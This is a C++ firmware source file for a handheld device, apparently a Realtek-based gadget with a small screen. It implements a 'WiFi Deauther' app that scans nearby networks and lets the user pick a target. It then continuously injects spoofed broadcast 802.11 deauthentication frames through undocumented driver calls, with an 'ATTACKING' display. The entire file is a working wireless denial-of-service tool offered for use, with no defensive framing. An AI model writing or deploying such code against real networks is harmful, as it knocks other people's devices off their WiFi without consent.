// ============================================================================
// wifi_deauther.cpp — WiFi Deauthentication tool (SpectraReaper ported)
// ============================================================================
#include "app.h"
#include "display.h"
#include "sound.h"
#include "statusbar.h"
#include <WiFi.h>
#include <wifi_conf.h>
#include <wifi_util.h>
#include <wifi_structures.h>
#include <vector>

#define FRAMES_PER_DEAUTH 20
#define STATUS_BAR_H 14
#define ROW_H 18
#define LIST_Y (STATUS_BAR_H + 14)
#define VISIBLE_ROWS 11
#define LABEL_X 4
#define RSSI_X 270

// Realtek WiFi driver external functions
extern uint8_t* rltk_wlan_info;
extern "C" void* alloc_mgtxmitframe(void* ptr);
extern "C" int dump_mgntframe(void* ptr, void* frame_control);
extern "C" void update_mgntframe_attrib(void* ptr, void* frame_control);

typedef struct {
  String ssid;
  String bssid_str;
  uint8_t bssid[6];
  short rssi;
  uint8_t channel;
} WiFiNetwork;

typedef struct {
  uint16_t frame_control;
  uint16_t duration;
  uint8_t destination[6];
  uint8_t source[6];
  uint8_t access_point[6];
  uint16_t sequence_number;
  uint16_t reason;
} DeauthFrame;

static std::vector<WiFiNetwork> _networks;
static uint8_t _selected = 0;
static uint8_t _scrollTop = 0;
static bool _scanning = false;
static bool _deauthActive = false;
static unsigned long _lastDeauthTime = 0;
static uint8_t _deauthTarget[6] = {0};
static uint8_t _deauthChannel = 1;
static uint16_t _frameCount = 0;
static bool _selectingTarget = true;

// ── WiFi frame helpers ─────────────────────────────────────────────────────
static void _sendRawMgmtFrame(void* frame, size_t length) {
  void* ptr = (void*)**(uint32_t**)(rltk_wlan_info + 0x10);
  void* frame_control = alloc_mgtxmitframe(ptr + 0xae0);
  if (frame_control != 0) {
    update_mgntframe_attrib(ptr, frame_control + 8);
    memset((void*)*(uint32_t*)((uint8_t*)frame_control + 0x80), 0, 0x68);
    uint8_t* frame_data = (uint8_t*)*(uint32_t*)((uint8_t*)frame_control + 0x80) + 0x28;
    memcpy(frame_data, frame, length);
    *(uint32_t*)((uint8_t*)frame_control + 0x14) = length;
    *(uint32_t*)((uint8_t*)frame_control + 0x18) = length;
    dump_mgntframe(ptr, frame_control);
  }
}

static void _sendDeauthFrame(uint8_t* bssid, uint16_t reason) {
  DeauthFrame frame = {
    0xc0,           // frame_control (deauth)
    0xffff,         // duration
    {0xff, 0xff, 0xff, 0xff, 0xff, 0xff},  // destination (broadcast)
    {0x00, 0x00, 0x00, 0x00, 0x00, 0x00},  // source (will be set)
    {0x00, 0x00, 0x00, 0x00, 0x00, 0x00},  // access_point (will be set)
    0,              // sequence_number
    reason          // reason code
  };
  
  memcpy(&frame.source, bssid, 6);
  memcpy(&frame.access_point, bssid, 6);
  memcpy(&frame.destination, (uint8_t*)"\xFF\xFF\xFF\xFF\xFF\xFF", 6);
  
  _sendRawMgmtFrame(&frame, sizeof(DeauthFrame));
}

// ── Scan callback ──────────────────────────────────────────────────────────
static rtw_result_t _scanHandler(rtw_scan_handler_result_t* scan_result) {
  if (scan_result->scan_complete == 0) {
    rtw_scan_result_t* record = &scan_result->ap_details;
    record->SSID.val[record->SSID.len] = 0;
    
    WiFiNetwork net;
    net.ssid = String((const char*)record->SSID.val);
    net.channel = record->channel;
    net.rssi = record->signal_strength;
    memcpy(&net.bssid, &record->BSSID, 6);
    
    char buf[18] = "XX:XX:XX:XX:XX:XX";
    snprintf(buf, sizeof(buf), "%02X:%02X:%02X:%02X:%02X:%02X",
             net.bssid[0], net.bssid[1], net.bssid[2],
             net.bssid[3], net.bssid[4], net.bssid[5]);
    net.bssid_str = buf;
    
    _networks.push_back(net);
  }
  return RTW_SUCCESS;
}

// ── Drawing ───────────────────────────────────────────────────────────────
static uint16_t _rssiColor(int32_t rssi) {
  if (rssi >= -60) return COLOR_GREEN;
  if (rssi >= -75) return COLOR_ORANGE;
  return COLOR_RED;
}

static void _drawSelectNetwork() {
  tftFillRect(0, STATUS_BAR_H, SCREEN_WIDTH, SCREEN_HEIGHT - STATUS_BAR_H, COLOR_BLACK);
  
  display.setTextColor(COLOR_ORANGE);
  display.setTextSize(1);
  display.setCursor(4, STATUS_BAR_H + 2);
  display.print("WiFi Deauther - Select Target");
  
  if (_scanning) {
    display.setTextColor(COLOR_GREY);
    display.setCursor(100, STATUS_BAR_H + 2);
    display.print("scanning...");
  } else {
    display.setTextColor(COLOR_GREY);
    display.setCursor(100, STATUS_BAR_H + 2);
    char buf[16];
    snprintf(buf, sizeof(buf), "%d found", (int)_networks.size());
    display.print(buf);
  }
  
  tftFillRect(0, STATUS_BAR_H + 12, SCREEN_WIDTH, 1, COLOR_GREY);
  
  if (_networks.size() == 0 && !_scanning) {
    display.setTextColor(COLOR_GREY);
    display.setCursor(80, SCREEN_HEIGHT / 2);
    display.print("No networks found");
    return;
  }
  
  uint8_t end = (_scrollTop + VISIBLE_ROWS < (uint8_t)_networks.size())
                ? _scrollTop + VISIBLE_ROWS
                : (uint8_t)_networks.size();
  
  for (uint8_t i = _scrollTop; i < end; i++) {
    uint16_t y = LIST_Y + (i - _scrollTop) * ROW_H;
    if (y + ROW_H > SCREEN_HEIGHT) break;
    
    uint16_t bg = (i == _selected) ? COLOR_DARKGREY : COLOR_BLACK;
    tftFillRect(0, y, SCREEN_WIDTH, ROW_H, bg);
    
    display.setTextColor((i == _selected) ? COLOR_CYAN : COLOR_WHITE);
    display.setCursor(LABEL_X, y + 5);
    String ssid = _networks[i].ssid;
    if (ssid.length() == 0) ssid = "(hidden)";
    if (ssid.length() > 28) ssid = ssid.substring(0, 27) + "~";
    display.print(ssid);
    
    display.setTextColor(_rssiColor(_networks[i].rssi));
    display.setCursor(RSSI_X, y + 5);
    display.print(_networks[i].rssi);
  }
  
  drawStatusBar();
}

static void _drawDeauthActive() {
  tftFillRect(0, STATUS_BAR_H, SCREEN_WIDTH, SCREEN_HEIGHT - STATUS_BAR_H, COLOR_BLACK);
  
  display.setTextColor(COLOR_RED);
  display.setTextSize(1);
  display.setCursor(4, STATUS_BAR_H + 2);
  display.print("WiFi Deauther - ATTACKING");
  
  tftFillRect(0, STATUS_BAR_H + 12, SCREEN_WIDTH, 1, COLOR_RED);
  
  // Display target info
  display.setTextColor(COLOR_ORANGE);
  display.setCursor(4, 50);
  display.print("Target:");
  
  display.setTextColor(COLOR_WHITE);
  display.setCursor(4, 70);
  String target = _networks[_selected].ssid;
  if (target.length() == 0) target = "(hidden)";
  if (target.length() > 32) target = target.substring(0, 31) + "~";
  display.print(target);
  
  display.setCursor(4, 90);
  display.print(_networks[_selected].bssid_str.c_str());
  
  display.setCursor(4, 110);
  char buf[32];
  snprintf(buf, sizeof(buf), "Channel: %d", _networks[_selected].channel);
  display.print(buf);
  
  // Frames sent
  display.setTextColor(COLOR_GREEN);
  display.setCursor(4, 150);
  snprintf(buf, sizeof(buf), "Frames: %u", _frameCount);
  display.print(buf);
  
  // Animation
  static uint8_t ani = 0;
  ani = (ani + 1) % 4;
  display.setTextColor(COLOR_RED);
  display.setCursor(4, 190);
  if (ani < 2) {
    display.print(">> DEAUTH ACTIVE <<");
  } else {
    display.print("   DEAUTH ACTIVE   ");
  }
  
  display.setTextColor(COLOR_GREY);
  display.setCursor(4, 210);
  display.setTextSize(1);
  display.print("MID: Stop");
  
  drawStatusBar();
}

// ── App lifecycle ──────────────────────────────────────────────────────────
static void deautherEnter() {
  _networks.clear();
  _selected = 0;
  _scrollTop = 0;
  _scanning = false;
  _deauthActive = false;
  _frameCount = 0;
  _selectingTarget = true;
  
  // Initial scan
  _scanning = true;
  WiFi.disconnect();
  delay(100);
  wifi_scan_networks(_scanHandler, NULL);
  delay(3000);
  _scanning = false;
  
  _drawSelectNetwork();
}

static void deautherUpdate(BtnEvent e) {
  // Handle button events
  if (e != BTN_NONE) {
    if (_deauthActive) {
      // Attack active state
      if (e == BTN_MID_TAP) {
        _deauthActive = false;
        _selectingTarget = true;
        _frameCount = 0;
        soundConfirm();
        _drawSelectNetwork();
      }
    }
    else {
      // Target selection state
      if (e == BTN_UP_TAP && _selected > 0) {
        _selected--;
        if (_selected < _scrollTop) {
          _scrollTop = _selected;
        }
        soundClick();
        _drawSelectNetwork();
      }
      else if (e == BTN_DN_TAP && _selected < (uint8_t)(_networks.size() - 1)) {
        _selected++;
        if (_selected >= _scrollTop + VISIBLE_ROWS) {
          _scrollTop = _selected - VISIBLE_ROWS + 1;
        }
        soundClick();
        _drawSelectNetwork();
      }
      else if (e == BTN_MID_TAP && _networks.size() > 0) {
        soundConfirm();
        _deauthActive = true;
        memcpy(_deauthTarget, _networks[_selected].bssid, 6);
        _deauthChannel = _networks[_selected].channel;
        _frameCount = 0;
        _lastDeauthTime = millis();
        _drawDeauthActive();
      }
    }
  }
  
  // Continuous deauth transmission (moved from deautherLoop)
  if (!_deauthActive) return;
  
  if (millis() - _lastDeauthTime >= 100) {
    _lastDeauthTime = millis();
    wext_set_channel("wlan0", _deauthChannel);
    
    for (int i = 0; i < FRAMES_PER_DEAUTH; i++) {
      _sendDeauthFrame(_deauthTarget, 0x06);
      _frameCount++;
      delay(5);
    }
    
    _drawDeauthActive();
  }
}

static void deautherExit() {
  _deauthActive = false;
  _networks.clear();
}

// ── Main loop update ───────────────────────────────────────────────────────
extern const App appWifiDeauther = {
  "WiFi Deauther",
  deautherEnter,
  deautherUpdate,
  deautherExit
};

// Called from app manager loop when this app is active
void deautherLoop() {
  if (!_deauthActive) return;
  
  if (millis() - _lastDeauthTime >= 100) {
    _lastDeauthTime = millis();
    wext_set_channel("wlan0", _deauthChannel);
    
    for (int i = 0; i < FRAMES_PER_DEAUTH; i++) {
      _sendDeauthFrame(_deauthTarget, 0x06);
      _frameCount++;
      delay(5);
    }
    
    _drawDeauthActive();
  }
}
